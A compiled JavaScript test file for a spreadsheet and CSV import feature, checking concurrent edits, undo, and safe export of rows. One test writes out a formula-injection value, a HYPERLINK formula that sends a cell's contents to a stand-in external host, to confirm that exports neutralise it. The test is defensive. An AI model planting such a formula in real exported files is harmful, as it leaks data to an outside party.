"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
// postgres-suite: postgres-863 (estimate 90 s)
/**
 * EXCEL-IN-1: between the check and the yes other people go on working, and
 * other files come in: nothing is added twice, and a file takes back only what
 * it made. And the rows it gives back come in again as they were.
 */
const strict_1 = __importDefault(require("node:assert/strict"));
const node_crypto_1 = require("node:crypto");
const node_test_1 = __importDefault(require("node:test"));
const storage_js_1 = require("../../packages/compiler/src/storage.js");
const file_import_world_js_1 = require("../helpers/file-import-world.js");
const file_jobs_world_js_1 = require("../helpers/file-jobs-world.js");
const workbook_js_1 = require("../helpers/workbook.js");
const BUILDER = (0, file_jobs_world_js_1.of)(file_jobs_world_js_1.VOYAGE, 'relation', 'builder');
const LIST = 'custom_lantern';
const HEAD = ['Code', 'Name', 'Price', 'Maker'];
const CAD = { 'currency-3': 'CAD' };
const column = (entity, name) => (0, storage_js_1.physicalNameFor)('column', (0, file_jobs_world_js_1.of)(entity, 'field', name));
(0, node_test_1.default)('what others do between the check and the yes', async (t) => {
    await (0, file_jobs_world_js_1.withFileJobs)(async (w) => {
        const add = async (entity, values, relations = {}) => {
            const recordId = (0, node_crypto_1.randomUUID)();
            const made = await w.f.invoke(`${entity.split('.').at(-1)}_create`, {
                recordId,
                legalEntityId: w.f.scope,
                values: Object.fromEntries(Object.entries(values).map(([name, value]) => [
                    (0, file_jobs_world_js_1.of)(entity, 'field', name),
                    value,
                ])),
                ...(Object.keys(relations).length && { relations }),
            }, (0, node_crypto_1.randomUUID)(), 'buyer');
            strict_1.default.equal(made.outcome, 'succeeded');
            return recordId;
        };
        const makers = async (name) => (await w.live(file_jobs_world_js_1.MAKER))
            .filter((row) => row[column(file_jobs_world_js_1.MAKER, 'name')] === name)
            .map((row) => String(row.record_id));
        const lanterns = async (mark) => (await w.live(file_jobs_world_js_1.LANTERN))
            .filter((row) => String(row[column(file_jobs_world_js_1.LANTERN, 'code')]).startsWith(mark))
            .map((row) => ({
            name: String(row[column(file_jobs_world_js_1.LANTERN, 'name')]),
            maker: String(row[(0, storage_js_1.physicalNameFor)('column', (0, file_jobs_world_js_1.of)(file_jobs_world_js_1.LANTERN, 'relation', 'maker') + '/target-record-id')]),
        }));
        const yes = async (page) => w.settle(LIST, await w.pressJob(LIST, page, 'begin'));
        const back = async (done) => (0, file_import_world_js_1.said)((await yes(await w.pressJob(LIST, done, 'undo'))).html);
        const review = (rows) => w.review(LIST, (0, file_jobs_world_js_1.sheet)([HEAD, ...rows]), CAD);
        await t.test('a maker that a colleague added meanwhile is used, and stays', async () => {
            const page = await review([
                ['A-1', 'One', { n: '1' }, 'Glow House'],
                ['A-2', 'Two', { n: '2' }, 'Glow House'],
            ]);
            strict_1.default.match((0, file_import_world_js_1.said)(page.html), /New because a row names it: Maker 1 record/u);
            const theirs = await add(file_jobs_world_js_1.MAKER, { name: 'Glow House' });
            const done = await yes(page);
            strict_1.default.match((0, file_import_world_js_1.said)(done.html), /Saved: 2\. Not saved: 0\./u);
            strict_1.default.deepEqual(await makers('Glow House'), [theirs]);
            strict_1.default.deepEqual((await lanterns('A-')).map(({ maker }) => maker), [theirs, theirs]);
            strict_1.default.match(await back(done), /Taken back: 2\. Stay: 0\./u);
            strict_1.default.deepEqual(await makers('Glow House'), [theirs]);
        });
        await t.test('a lantern that a colleague added meanwhile is not added again', async () => {
            const rows = [['B-1', 'One', { n: '1' }, null]];
            await back(await yes(await review(rows)));
            const page = await review(rows);
            await add(file_jobs_world_js_1.LANTERN, { code: 'B-1', name: 'By hand' });
            const done = await yes(page);
            strict_1.default.match((0, file_import_world_js_1.said)(done.html), /It was added since you read this/u);
            strict_1.default.deepEqual((await lanterns('B-')).map(({ name }) => name), ['By hand']);
        });
        await t.test('a maker that another file made does not hold up taking this one back', async () => {
            const first = await review([['C-1', 'One', { n: '1' }, 'Fen Lamps']]);
            const second = await review([
                ['C-2', 'Two', { n: '2' }, 'Fen Lamps'],
            ]);
            const [one, two] = [await yes(first), await yes(second)];
            const [maker] = await makers('Fen Lamps');
            strict_1.default.ok(maker);
            strict_1.default.match(await back(one), /Taken back: 1\. Stay: 0\./u);
            strict_1.default.match(await back(two), /Taken back: 1\. Stay: 0\./u);
            strict_1.default.deepEqual(await lanterns('C-'), []);
        });
        await t.test('a voyage added by hand is known by its number and its builder', async () => {
            const theirs = await add(file_jobs_world_js_1.MAKER, { name: 'Tern Yard' });
            await add(file_jobs_world_js_1.MAKER, { name: 'Heron Yard' });
            await add(file_jobs_world_js_1.VOYAGE, { number: 'V-1' }, { [BUILDER]: theirs });
            const list = 'custom_voyage';
            const page = await w.review(list, (0, file_jobs_world_js_1.sheet)([
                ['Number', 'Builder', 'Harbour'],
                ['V-1', 'Tern Yard', 'Northpoint'],
                ['V-1', 'Heron Yard', 'Northpoint'],
            ]));
            strict_1.default.match((0, file_import_world_js_1.said)(page.html), /New 1 record with 1 line/u);
            strict_1.default.match((0, file_import_world_js_1.said)(page.html), /2 A record with this Number and Builder is there already/u);
        });
        await t.test('many missing names come in also where a piece has no time left for its first row', async () => {
            const page = await review(Array.from({ length: 12 }, (_, at) => [
                `N-${String(at)}`,
                'Lamp',
                { n: '1' },
                `New maker ${String(at)}`,
            ]));
            // A slow server: a piece has its rows when its second is over.
            const take = 'platform.bulk_job_take(uuid,uuid,boolean,integer,integer)';
            const { rows } = await w.f.pool.query('SELECT pg_get_functiondef($1::regprocedure) AS is', [take]);
            const slow = rows[0].is.replace(/\bBEGIN\b/u, 'BEGIN PERFORM pg_sleep(1.1);');
            strict_1.default.notEqual(slow, rows[0].is);
            await w.f.pool.query(slow);
            try {
                let now = await w.pressJob(LIST, page, 'begin');
                for (let looks = 0; looks < 12 && /data-import-standing="running"/u.test(now.html); looks++)
                    now = await w.look(LIST, page.jobId);
                strict_1.default.match((0, file_import_world_js_1.said)(now.html), /Saved: 12\. Not saved: 0\./u);
            }
            finally {
                await w.f.pool.query(rows[0].is);
            }
            const made = await lanterns('N-');
            strict_1.default.equal(new Set(made.map(({ maker }) => maker)).size, 12);
            for (let at = 0; at < 12; at++)
                strict_1.default.equal((await makers(`New maker ${String(at)}`)).length, 1);
        });
        await t.test('rows that are given back run nothing in a spreadsheet, and come in as they were', async () => {
            const link = '=HYPERLINK("http://example.test/?"&A2,"open")';
            const page = await review([
                ['+1 555 0100', link, { n: '-5.25' }, 'Nobody At All, Twice'],
                // One apostrophe before such a sign is the quoting of a file that
                // was given back, so words that really begin with one have two.
                ['D-2', "''=kept", { e: '#N/A' }, null],
                ['+1 555 0101', '@home', { e: '#N/A' }, null],
            ]);
            const { text } = w.givenBack(page.html);
            strict_1.default.doesNotMatch(text, /"[=+@]/u);
            strict_1.default.match(text, /"'\+1 555 0101","'@home"/u);
            const lines = text.replaceAll('#N/A', '7').replace(/^\uFEFF/u, '');
            const again = await w.upload(LIST, Buffer.from(lines), 'to correct.csv');
            const checked = await w.settle(LIST, await w.postForm(LIST, { ...w.columnsOf(again.html), ...CAD }));
            await yes(checked);
            const codes = (await w.live(file_jobs_world_js_1.LANTERN)).map((row) => [
                row[column(file_jobs_world_js_1.LANTERN, 'code')],
                row[column(file_jobs_world_js_1.LANTERN, 'name')],
            ]);
            for (const row of [
                ['+1 555 0101', '@home'],
                ['D-2', "'=kept"],
            ])
                strict_1.default.ok(codes.some((one) => String(one) === String(row)), `${String(row)}: ${JSON.stringify(codes)}`);
            // The same rows, saved as a workbook by the spreadsheet.
            const cells = [
                ['Code', 'Name', 'Price', 'Maker', 'Why it was not saved'],
                ["'+1 555 0102", `'${link}`, { n: '3' }, null, 'Price: wrong'],
            ];
            const read = await w.upload(LIST, (0, workbook_js_1.workbook)((0, file_jobs_world_js_1.sheet)(cells)));
            await yes(await w.settle(LIST, await w.postForm(LIST, { ...w.columnsOf(read.html), ...CAD })));
            strict_1.default.deepEqual((await w.live(file_jobs_world_js_1.LANTERN))
                .filter((row) => /0102$/u.test(String(row[column(file_jobs_world_js_1.LANTERN, 'code')])))
                .map((row) => [
                row[column(file_jobs_world_js_1.LANTERN, 'code')],
                row[column(file_jobs_world_js_1.LANTERN, 'name')],
            ]), [['+1 555 0102', link]]);
            // Somebody deleted the column of reasons first.
            const without = [
                ['Code', 'Name', 'Price'],
                ["'+1 555 0103", "'@home", { n: '3' }],
            ];
            const plain = await w.upload(LIST, (0, workbook_js_1.workbook)((0, file_jobs_world_js_1.sheet)(without)));
            await yes(await w.settle(LIST, await w.postForm(LIST, { ...w.columnsOf(plain.html), ...CAD })));
            const csv = await w.upload(LIST, Buffer.from("Code,Name,Price\n'+1 555 0104,'@home,3\n"), 'to correct.csv');
            await yes(await w.settle(LIST, await w.postForm(LIST, { ...w.columnsOf(csv.html), ...CAD })));
            strict_1.default.deepEqual((await w.live(file_jobs_world_js_1.LANTERN))
                .filter((row) => /010[34]$/u.test(String(row[column(file_jobs_world_js_1.LANTERN, 'code')])))
                .map((row) => `${String(row[column(file_jobs_world_js_1.LANTERN, 'code')])} ${String(row[column(file_jobs_world_js_1.LANTERN, 'name')])}`)
                .sort(), ['+1 555 0103 @home', '+1 555 0104 @home']);
        });
    }, (0, file_jobs_world_js_1.jobRelease)([
        (0, file_jobs_world_js_1.lanternPage)({
            same: [(0, file_jobs_world_js_1.of)(file_jobs_world_js_1.LANTERN, 'field', 'code')],
            ifSame: 'replace',
            makeMissing: [(0, file_jobs_world_js_1.of)(file_jobs_world_js_1.LANTERN, 'relation', 'maker')],
        }),
        {
            kind: 'addLink',
            entity: file_jobs_world_js_1.VOYAGE,
            label: 'Builder',
            target: file_jobs_world_js_1.MAKER,
            required: false,
        },
        (0, file_jobs_world_js_1.voyagePage)({ same: [(0, file_jobs_world_js_1.of)(file_jobs_world_js_1.VOYAGE, 'field', 'number'), BUILDER] }),
    ]));
});
